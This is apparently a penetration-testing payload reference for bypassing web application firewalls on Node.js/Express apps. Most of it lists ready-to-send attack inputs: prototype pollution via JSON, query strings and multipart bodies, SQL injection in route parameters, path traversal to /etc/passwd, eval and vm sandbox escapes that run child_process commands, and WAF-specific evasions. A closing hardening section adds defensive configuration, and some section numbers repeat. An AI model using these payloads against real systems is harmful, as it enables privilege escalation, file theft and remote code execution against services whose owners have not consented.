---
id: WAF-TECH-005
title: Node.js / Express WAF Bypass Payloads
category: Technology-Specific Bypasses
target_framework: Node.js / Express
framework_versions: "Express 4.x - 5.x, Node.js 16.x - 20.x"
severity_range: Medium-Critical
---

# Node.js / Express WAF Bypass Payloads

## Framework-Specific Attack Surface

Node.js/Express characteristics affecting WAF bypass:
- **Middleware Chain** - Order-dependent request processing
- **Body Parsers** - `express.json()`, `express.urlencoded()`, `multer`
- **Route Parameters** - `:param`, `*wildcard`, regex params
- **Query String Parsing** - `qs` library (extended parsing)
- **Prototype Pollution** - `Object.prototype` manipulation
- **Event Loop** - Async handling, timing attacks
- **npm Ecosystem** - Supply chain, deserialization

---

## 1. Body Parser Bypasses

### JSON Parser (`express.json()`)
```bash
# Standard JSON
POST /api/users
Content-Type: application/json
{"name": "test", "is_admin": true}

# Prototype pollution via JSON
{"__proto__": {"isAdmin": true}}
{"constructor": {"prototype": {"isAdmin": true}}}

# Deep prototype pollution
{"a": {"__proto__": {"polluted": true}}}

# Array pollution
{"__proto__": {"0": "polluted", "1": "also"}}

# Pollution via nested objects
{"user": {"__proto__": {"isAdmin": true}}}
```

### URL-encoded Parser (`express.urlencoded({ extended: true })`)
```bash
# qs library allows rich objects
POST /api/users
Content-Type: application/x-www-form-urlencoded

# Nested objects
user[name]=test&user[is_admin]=true

# Array
tags[]=tag1&tags[]=tag2&tags[__proto__][polluted]=true

# Deep nesting
a[b][c][__proto__][polluted]=true

# Prototype pollution
__proto__[isAdmin]=true
constructor[prototype][isAdmin]=true
```

### Raw Body Parser
```bash
# If using express.raw()
POST /api/webhook
Content-Type: application/octet-stream

# Raw payload bypass
<xml><user>admin</user></xml>
{"malicious": "payload"}
```

---

## 2. Query String Parser (`qs` Library)

### Deep Object Injection
```bash
GET /api/users?filter[name]=test&filter[__proto__][isAdmin]=true
GET /api/users?sort=name&__proto__[polluted]=true

# Array pollution
GET /api/users?tags[]=tag1&tags[]=tag2&tags[__proto__][x]=y

# Deep nesting
GET /api/users?a[b][c][d][__proto__][polluted]=true

# Prototype via constructor
GET /api/users?constructor[prototype][isAdmin]=true
```

### Array Manipulation
```bash
# Override array methods
GET /api/users?users[__proto__][push]=malicious
GET /api/users?users[constructor][prototype][push]=malicious

# Pollute Array.prototype
GET /api/users?__proto__[0]=polluted
```

---

## 3. Route Parameter Injection

### Path Parameters
```bash
# Express route: /users/:id
GET /users/1' OR '1'='1
GET /users/1%20UNION%20SELECT%20*%20FROM%20users--

# Regex route: /users/:id(\\d+)
GET /users/1;DROP TABLE users--

# Optional params: /users/:id?
GET /users/
GET /users/1' OR '1'='1
```

### Wildcard Routes
```bash
# Express: /files/*
GET /files/../../etc/passwd
GET /files/..%2f..%2fetc%2fpasswd
GET /files/..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts

# Route: /api/:version/users/:id
GET /api/v1/users/1' OR '1'='1
```

---

## 4. Prototype Pollution

### JSON Pollution
```bash
# Via body parser
POST /api/users
Content-Type: application/json

{
  "username": "test",
  "__proto__": {
    "isAdmin": true,
    "role": "admin"
  }
}

# Via query string
GET /api/users?__proto__[isAdmin]=true

# Via headers (if parsed)
GET /api/users
X-Custom-Header: {"__proto__": {"polluted": true}}
```

### Constructor Pollution
```bash
POST /api/users
Content-Type: application/json

{
  "constructor": {
    "prototype": {
      "isAdmin": true,
      "role": "admin"
    }
  }
}
```

### Pollution Impact
```javascript
// After pollution, these checks pass:
if (user.isAdmin) { /* admin access */ }
if (req.body.constructor.prototype.polluted) { /* vulnerable */ }
if ({}.polluted) { /* all objects polluted */ }
```

---

## 5. Path Traversal / Directory Traversal

### Static File Serving
```bash
# express.static() without proper root
app.use(express.static('public'));

// Path traversal
GET /../../etc/passwd
GET /..%2f..%2fetc%2fpasswd
GET /..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts
GET /%2e%2e%2f%2e%2e%2fetc%2fpasswd
GET /%252e%252e%252f%252e%252e%252fetc%252fpasswd  # Double encoded

# Null byte (older Node)
GET /../../etc/passwd%00
```

### sendFile / download
```javascript
// res.sendFile() / res.download()
app.get('/download/:file', (req, res) => {
  res.sendFile(path.join(__dirname, 'uploads', req.params.file));
});

// Path traversal
GET /download/../../etc/passwd
GET /download/..%2f..%2fetc%2fpasswd
```

---

## 5. Prototype Pollution Gadgets

### Express/Connect Middleware
```javascript
// After pollution, these may be affected:
app.use((req, res, next) => {
  // If middleware checks req.body.isAdmin
  if (req.body.isAdmin) { /* admin */ }
  
  // If uses req.query.sort
  User.find().sort(req.query.sort);  // Polluted sort
  
  // If uses res.locals
  res.render('view', { user: req.user });  // Polluted locals
});
```

### Popular Library Gadgets
```bash
# lodash.merge / _.defaultsDeep
_.merge({}, JSON.parse('{"__proto__": {"polluted": true}}'));

# jQuery.extend
$.extend(true, {}, JSON.parse('{"__proto__": {"polluted": true}}'));

# express-validator
// If validation uses user input in schema

# helmet
// If CSP uses user input
```

---

## 6. Deserialization / Eval

### `eval()` / `vm` Module
```javascript
// If user input passed to eval
eval(userInput);

// Payload
userInput: "require('child_process').exec('id')"
userInput: "require('fs').readFileSync('/etc/passwd')"
userInput: "global.process.mainModule.require('child_process').exec('id')"
```

### `vm.runInNewContext`
```javascript
const vm = require('vm');
vm.runInNewContext(userCode, { console });

// Escape sandbox
userCode: "this.constructor.constructor('return process')().mainModule.require('child_process').exec('id')"
```

### `require()` Injection
```javascript
// If dynamic require
const mod = require(userInput);

// Payload
userInput: "child_process"
userInput: "fs"
userInput: "./../../etc/passwd"
userInput: "/etc/passwd"
```

---

## 6. HTTP Parameter Pollution (HPP)

### Express Query Parsing
```bash
# Express merges duplicate params into array
GET /api/users?role=user&role=admin
// req.query.role = ['user', 'admin']

# If code uses req.query.role directly
User.find({ role: req.query.role });
// Becomes: { role: ['user', 'admin'] } - matches both!

# Pollute with prototype
GET /api/users?role=user&role[__proto__][polluted]=true
```

### Body Parser HPP
```bash
POST /api/users
Content-Type: application/x-www-form-urlencoded

email=user@test.com&email=admin@evil.com
// req.body.email = ['user@test.com', 'admin@evil.com']
```

---

## 7. Middleware Chain Bypass

### Order-Dependent Bypass
```javascript
// Middleware order matters
app.use(helmet());           // 1. Security headers
app.use(rateLimit());        // 2. Rate limiting
app.use(bodyParser.json());  // 3. Parse body
app.use(auth());             // 4. Auth
app.use(validate());         // 5. Validate

// If attacker sends request BEFORE body parser
// Raw body bypasses validation
```

### Skip Middleware
```bash
# If middleware checks specific header
GET /api/admin
X-Skip-Validation: true
X-Internal-Request: true
X-Forwarded-For: 127.0.0.1
```

---

## 8. WAF-Specific Node.js/Express Bypasses

### Cloudflare
```bash
# Cloudflare may not parse multipart well
# Test prototype pollution via multipart
POST /api/upload
Content-Type: multipart/form-data

------WebKitFormBoundary
Content-Disposition: form-data; name="__proto__[isAdmin]"

true
------WebKitFormBoundary--
```

### ModSecurity (CRS)
```bash
# Rule 941100 (XSS) - test prototype pollution
# Rule 942430 (SQLi) - test parameter pollution
# Rule 933160 (RCE) - test eval injection

# Test JSON parser bypass
POST /api/users
Content-Type: application/json

{"__proto__": {"isAdmin": true}}
```

### AWS WAF
```bash
# AWS WAF may miss Node.js specific patterns
# Test query string pollution
GET /api/users?__proto__[isAdmin]=true
```

---

## 9. Verification Checklist

| Test | Payload | Expected Bypass |
|------|---------|-----------------|
| JSON Prototype Pollution | `{"__proto__": {"isAdmin": true}}` | Privilege escalation |
| Query String Pollution | `?__proto__[isAdmin]=true` | Privilege escalation |
| Constructor Pollution | `{"constructor": {"prototype": {"isAdmin": true}}}` | Privilege escalation |
| HPP | `?role=user&role=admin` | Auth bypass |
| Path Traversal | `/download/../../etc/passwd` | File read |
| Body Parser | `express.json()` + pollution | Object pollution |
| Eval Injection | `require('child_process').exec('id')` | RCE |
| Static Files | `/../../etc/passwd` | File disclosure |

---

## 10. Configuration Hardening (Defense)

```javascript
// app.js - Secure Express setup
const express = require('express');
const helmet = require('helmet');
const rateLimit = require('express-rate-limit');
const hpp = require('hpp');
const mongoSanitize = require('express-mongo-sanitize');
const xss = require('xss-clean');

const app = express();

// Security headers
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc: ["'self'"],
      styleSrc: ["'self'", "'unsafe-inline'"],
      imgSrc: ["'self'", "data:", "https:"],
    }
  },
  hsts: { maxAge: 31536000, includeSubDomains: true }
});

// Prevent HTTP Parameter Pollution
app.use(hpp());

// Prevent MongoDB injection
app.use(mongoSanitize());

// Prevent XSS
app.use(xss());

// Rate limiting
const limiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 100, // limit each IP to 100 requests per windowMs
  message: 'Too many requests from this IP'
});
app.use('/api/', limiter);

// Body parser with limits
app.use(express.json({ 
  limit: '10kb',
  strict: true,
  verify: (req, res, buf) => {
    req.rawBody = buf;
  }
}));
app.use(express.urlencoded({ 
  extended: true, 
  limit: '10kb',
  parameterLimit: 100
}));

// Disable X-Powered-By
app.disable('x-powered-by');

// Secure cookies
app.use(session({
  secret: process.env.SESSION_SECRET,
  resave: false,
  saveUninitialized: false,
  cookie: {
    secure: true,      // HTTPS only
    httpOnly: true,    // No JS access
    sameSite: 'strict', // CSRF protection
    maxAge: 24 * 60 * 60 * 1000 // 24 hours
  }
}));

// Prototype pollution protection
Object.freeze(Object.prototype);
Object.freeze(Array.prototype);

// Custom middleware to detect pollution
app.use((req, res, next) => {
  if (req.body && req.body.__proto__) {
    delete req.body.__proto__;
  }
  if (req.body && req.body.constructor?.prototype) {
    delete req.body.constructor.prototype;
  }
  if (req.query && req.query.__proto__) {
    delete req.query.__proto__;
  }
  next();
});

// Input validation
const { body, query, param, validationResult } = require('express-validator');

app.post('/api/users',
  body('email').isEmail().normalizeEmail(),
  body('password').isLength({ min: 8 }),
  body('name').trim().escape(),
  (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) {
      return res.status(400).json({ errors: errors.array() });
    }
    // Process...
  }
);

// Static file serving - secure
app.use('/static', express.static('public', {
  dotfiles: 'ignore',
  etag: true,
  maxAge: '1d',
  redirect: false,
  setHeaders: (res, path) => {
    res.set('X-Content-Type-Options', 'nosniff');
  }
}));

// Error handling - no stack traces in production
app.use((err, req, res, next) => {
  console.error(err.stack);
  res.status(500).json({ error: 'Internal server error' });
});
```

```javascript
// package.json - Security dependencies
{
  "dependencies": {
    "helmet": "^7.0.0",
    "hpp": "^0.2.3",
    "express-mongo-sanitize": "^2.2.0",
    "xss-clean": "^0.1.4",
    "express-rate-limit": "^7.0.0",
    "express-validator": "^7.0.0"
  }
}
```
